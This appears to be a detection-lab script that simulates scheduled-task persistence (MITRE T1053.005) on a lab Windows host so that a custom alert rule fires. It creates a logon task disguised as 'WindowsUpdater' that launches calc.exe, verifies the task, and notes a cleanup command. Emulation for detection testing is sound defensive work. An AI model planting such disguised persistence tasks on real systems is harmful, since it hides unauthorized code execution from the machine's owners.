# ============================================================
# Attack 7 — Scheduled Task Persistence
# MITRE ATT&CK: T1053.005 (Scheduled Task/Job: Scheduled Task)
# Target: win10-victim (192.168.100.81, elevated PowerShell)
#
# Custom Alert: Rule 100104 (Level 10 — Event 4688 / schtasks)
# ============================================================
# WARNING: Run ONLY in an isolated lab environment you own.
# ============================================================

Get-Date -Format "yyyy-MM-dd HH:mm:ss zzz"

# Create persistence task running calc.exe at user logon
schtasks /create /tn "WindowsUpdater" /tr "cmd.exe /c calc.exe" /sc onlogon /f

# Verify task creation
schtasks /query /tn "WindowsUpdater"

# Cleanup after testing:
# schtasks /delete /tn "WindowsUpdater" /f
